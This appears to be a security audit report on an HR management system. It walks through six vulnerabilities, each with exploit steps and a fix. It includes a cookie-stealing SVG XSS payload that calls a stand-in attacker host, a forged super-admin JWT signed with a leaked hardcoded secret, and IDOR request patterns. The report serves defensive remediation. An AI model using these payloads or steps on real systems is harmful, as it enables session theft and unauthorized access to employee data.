# 05. Security Assessment & Exploit Analysis Report

> **Target System**: CMK Enterprise HRMS  
> **Assessment Scope**: Full-Stack Security Review (Frontend, Backend, Database, File Storage, Auth & Integrations)  
> **Auditor**: Senior Application Security Reviewer & Architect  
> **Classification**: Highly Confidential  

---

## 1. Executive Security Summary

A comprehensive, read-only application security review was conducted across the CMK HRMS platform. The application demonstrates solid multi-tenant relational isolation in its core Prisma database schema, modern bcrypt password hashing, and clean TypeScript interfaces.

However, several **Critical and High-severity security vulnerabilities** were identified that compromise the confidentiality, integrity, and availability of the system. Most notably:
1. **Systemic Authentication Compromise**: A hardcoded fallback secret allows total offline administrative JWT forging if `.env` configuration is omitted or misconfigured.
2. **Confidential PII Exposure**: Uploaded government KYC documents (Aadhaar cards, PAN cards, passports, bank details) are statically served over the web without authentication.
3. **Broken Object and Function Level Authorization (IDOR & BFLA)**: Standard employees can view and file fraudulent expenses under peers, while Department Managers can inspect executive salaries across the entire organization.
4. **Unprotected Hardware Webhooks**: External biometric punch ingestion lacks cryptographic validation or API keys.

---

## 2. In-Depth Vulnerability Profiles & Exploit Scenarios

### SEC-01: Offline Super Admin JWT Token Forgery via Hardcoded Secret
- **Identifier**: `AUD-0001`
- **OWASP Category**: A02:2021 – Cryptographic Failures / A07:2021 – Identification and Authentication Failures
- **CVSS v3.1 Base Score**: **9.8 (Critical)** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`
- **Location**: `backend/src/config/env.ts:42`

#### Technical Details
The environment configuration code defines:
```typescript
JWT_SECRET: process.env.JWT_SECRET || 'cmk_hrms_super_secure_enterprise_jwt_secret_key_2026_!@#$',
```
If an operator deploys the backend container, serverless function, or staging environment without an explicit `JWT_SECRET` environment variable, the application falls back to this hardcoded string without warning.

#### Step-by-Step Exploit Scenario
1. An external attacker notices that the target organization is hosting CMK HRMS.
2. The attacker uses standard open-source tools (e.g. `jsonwebtoken` in Node or PyJWT) to sign a forged token using the known secret key `cmk_hrms_super_secure_enterprise_jwt_secret_key_2026_!@#$`:
   ```json
   {
     "id": "admin-compromised",
     "email": "attacker@evil.com",
     "role": "super_admin",
     "companyId": "comp-1"
   }
   ```
3. The attacker issues an HTTP request:
   ```http
   GET /api/v1/employees HTTP/1.1
   Host: hrms.target.com
   Authorization: Bearer <forged_token>
   ```
4. Because the server signed with the fallback secret, `jwt.verify()` succeeds, and the attacker is granted immediate Super Administrator privileges across the entire platform.

#### Remediation
Remove the default value. Require explicit presence of `JWT_SECRET` during server bootstrap, crashing the process if missing:
```typescript
if (!process.env.JWT_SECRET || process.env.JWT_SECRET.length < 32) {
  throw new Error('FATAL: JWT_SECRET environment variable must be set with minimum 32 characters.');
}
```

---

### SEC-02: Public Unauthenticated Exposure of Sensitive KYC & Uploads
- **Identifier**: `AUD-0002`
- **OWASP Category**: A01:2021 – Broken Access Control
- **CVSS v3.1 Base Score**: **8.6 (High / Critical Compliance)** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`
- **Location**: `backend/src/index.ts:128`

#### Technical Details
The Express server entrypoint mounts the static file middleware:
```typescript
app.use('/uploads', express.static(uploadsDir));
```
Multer saves employee identity documents directly into this directory:
```typescript
const safeName = `${crypto.randomUUID()}${ext}`;
```
Although filenames use random UUIDs, any user who uploads a document receives the file URL in the API response or client state. Furthermore, URLs may be shared, logged, or indexed.

#### Step-by-Step Exploit Scenario
1. An employee uploads an Aadhaar card or PAN card in the onboarding portal.
2. The static file path `/uploads/3a7b...-aadhaar.pdf` is transmitted in client state.
3. If this link is shared in an email, chat, or browser history, any unauthenticated third party anywhere in the world can fetch the file directly by opening `https://hrms.target.com/uploads/3a7b...-aadhaar.pdf`.
4. No JWT token or authentication header is required, resulting in a statutory data privacy breach (violating Indian DPDP Act and GDPR).

#### Remediation
Remove `app.use('/uploads', express.static(uploadsDir))`. Ensure all file access passes through `DocumentController.download` and `DocumentController.view`, which check that:
- The user is logged in.
- The document belongs to the caller's tenant company.
- The caller is either a Super Admin, HR Manager, or the specific employee who owns the document.

---

### SEC-03: Insecure Direct Object Reference (IDOR) in Expense Claims
- **Identifier**: `AUD-0003`
- **OWASP Category**: A01:2021 – Broken Access Control
- **CVSS v3.1 Base Score**: **8.1 (High)** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- **Location**: `backend/src/controllers/expense.controller.ts:10, 23`

#### Technical Details
In `ExpenseController.getClaims`:
```typescript
const employeeId = isElevated ? (req.query.employeeId as string) : (req.query.employeeId as string || req.user!.employee?.id);
```
In `ExpenseController.submitClaim`:
```typescript
const employeeId = req.body.employeeId || req.user!.employee?.id;
```
For standard employees (`isElevated === false`), the controller honors `req.query.employeeId` and `req.body.employeeId` directly from client input instead of forcing the caller's own ID.

#### Step-by-Step Exploit Scenario
1. Low-privilege Employee A logs into the application and inspects network requests.
2. Employee A calls `GET /api/v1/expense?employeeId=<victim_employee_id>`.
3. The server queries the database filtering by `<victim_employee_id>` and returns all reimbursement claims, doctor prescriptions, travel tickets, and financial receipts belonging to Employee B.
4. Furthermore, Employee A issues `POST /api/v1/expense/claim` with `body: { employeeId: "<victim_employee_id>", amount: 50000, description: "Travel" }`. The server creates a claim attributed to Employee B without Employee B's knowledge.

#### Remediation
Strictly ignore client-supplied `employeeId` parameters for non-elevated users:
```typescript
const employeeId = isElevated ? (req.query.employeeId as string) : req.user!.employee?.id;
```

---

### SEC-04: Arbitrary File Extension Upload via Multer DiskStorage
- **Identifier**: `AUD-0004`
- **OWASP Category**: A04:2021 – Insecure Design / File Upload Vulnerabilities
- **CVSS v3.1 Base Score**: **7.5 (High)** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- **Location**: `backend/src/middleware/upload.middleware.ts:22`

#### Technical Details
The upload middleware validates `file.mimetype` against `ALLOWED_MIME_TYPES`, but names the file on disk using:
```typescript
const ext = path.extname(file.originalname).toLowerCase();
const safeName = `${crypto.randomUUID()}${ext}`;
```
MIME types supplied in HTTP multipart requests are completely controllable by the client. An attacker can set `Content-Type: image/png` while naming the file `payload.html`, `payload.svg`, or `payload.shtml`.

#### Step-by-Step Exploit Scenario
1. An authenticated employee uploads a malicious SVG or HTML file containing embedded JavaScript: `<svg onload="fetch('https://attacker.com/steal?c='+document.cookie)"><circle cx="50" cy="50" r="40"/></svg>`.
2. The attacker sets the upload request header: `Content-Type: image/svg+xml` or `image/png`.
3. Multer verifies the spoofed MIME type and writes `<uuid>.svg` or `<uuid>.html` to disk.
4. When an HR Manager clicks to view the employee's "KYC Document", the browser renders the file inline, executing the embedded script in the HR Manager's session (Stored XSS).

#### Remediation
1. Map allowed MIME types to a strict whitelist of permitted extensions:
   ```typescript
   const MIME_TO_EXT: Record<string, string> = {
     'application/pdf': '.pdf',
     'image/png': '.png',
     'image/jpeg': '.jpg',
     'image/webp': '.webp'
   };
   ```
2. Derive the disk filename extension exclusively from the validated MIME type mapping, never from `file.originalname`.

---

### SEC-05: Broken Function Level Authorization: Salary Structure Leak
- **Identifier**: `AUD-0005`
- **OWASP Category**: A01:2021 – Broken Access Control
- **CVSS v3.1 Base Score**: **7.7 (High)** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`
- **Location**: `backend/src/controllers/payroll.controller.ts:316`

#### Technical Details
```typescript
// In getSalaryStructure:
if (
  req.user!.role === 'employee' &&
  employeeId !== req.user!.employee?.id &&
  employeeId !== req.user!.id
) {
  return sendForbidden(res, 'Access denied: You are not authorized...');
}
```
The authorization guard checks `req.user!.role === 'employee'`. Users with role `'department_manager'` are not employees, so the `if` condition evaluates to false. Furthermore, the route `GET /payroll/structure/:employeeId` does not have role restriction middleware in `payroll.routes.ts`.

#### Step-by-Step Exploit Scenario
1. A mid-level Department Manager logs into the portal.
2. The manager sends `GET /api/v1/payroll/structure/<ceo_or_director_employee_id>`.
3. The server executes `PayrollService.getOrCreateSalaryStructure` and returns the executive's complete compensation breakdown (Basic, HRA, Special Allowances, Gross CTC, Net Pay).

#### Remediation
Guard the endpoint so that only `super_admin` and `hr_manager` can query arbitrary employees' compensation, while all other roles (including department managers) can only query their own:
```typescript
const isElevated = ['super_admin', 'hr_manager'].includes(req.user!.role);
const isSelf = employeeId === req.user!.employee?.id || employeeId === req.user!.id;
if (!isElevated && !isSelf) {
  return sendForbidden(res, 'Access denied: Insufficient permissions to view salary structure');
}
```

---

### SEC-06: Unauthenticated Biometric Webhook Ingestion
- **Identifier**: `AUD-0010`
- **OWASP Category**: A07:2021 – Identification and Authentication Failures
- **CVSS v3.1 Base Score**: **7.5 (High)** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`
- **Location**: `backend/src/routes/attendance.routes.ts:13`

#### Technical Details
`POST /api/v1/attendance/biometric-webhook` is routed without authentication or verification middleware. Anyone on the internet who can reach the server can post arbitrary punch JSON payloads.

#### Step-by-Step Exploit Scenario
1. An attacker discovers the endpoint URL.
2. The attacker sends POST requests with spoofed employee attendance timestamps:
   ```json
   {
     "deviceSerial": "ZK-DEMO-01",
     "enrollId": "EMP-042",
     "punchTime": "2026-10-14T09:00:00Z",
     "punchType": "IN"
   }
   ```
3. The server records valid attendance for absent employees or fabricates overtime hours, directly manipulating monthly payroll payouts.

#### Remediation
Implement HMAC signature verification (e.g. `X-Hub-Signature-256`) or require an API key header (`X-Device-Token`) validated against registered devices in `AttendanceIntegrationDevice`.

---

## 3. OWASP Top 10 (2021) Compliance Scorecard

| OWASP Category | Application Status | Primary Findings | Risk Level |
| :--- | :--- | :--- | :---: |
| **A01: Broken Access Control** | **Non-Compliant** | SEC-02 (Uploads), SEC-03 (Expenses), SEC-05 (Salary Structure) | 🔴 Critical |
| **A02: Cryptographic Failures** | **Non-Compliant** | SEC-01 (Hardcoded JWT secret fallback) | 🔴 Critical |
| **A03: Injection** | **Compliant** | Prisma parameterized queries prevent SQL injection | 🟢 Low |
| **A04: Insecure Design** | **Non-Compliant** | SEC-04 (File extension bypass), SEC-06 (Webhook bypass) | 🟠 High |
| **A05: Security Misconfiguration**| **Non-Compliant** | SEC-08 (Token in URL query), SEC-09 (Missing rate limits) | 🟠 High |
| **A06: Vulnerable Components** | **Non-Compliant** | SEC-10 (`proxy-addr`, `xlsx` CVEs) | 🟠 High |
| **A07: Identification & Auth** | **Non-Compliant** | SEC-07 (Demo token fallback), unthrottled login | 🟠 High |
| **A08: Software & Data Integrity**| **Needs Attention** | Unlocked leave concurrency race condition (AUD-0018) | 🟡 Medium |
| **A09: Logging & Monitoring** | **Non-Compliant** | Sensitive operations missing from AuditLog (AUD-0025) | 🟡 Medium |
| **A10: SSRF** | **Compliant** | No outbound user-controllable HTTP requests found | 🟢 Low |
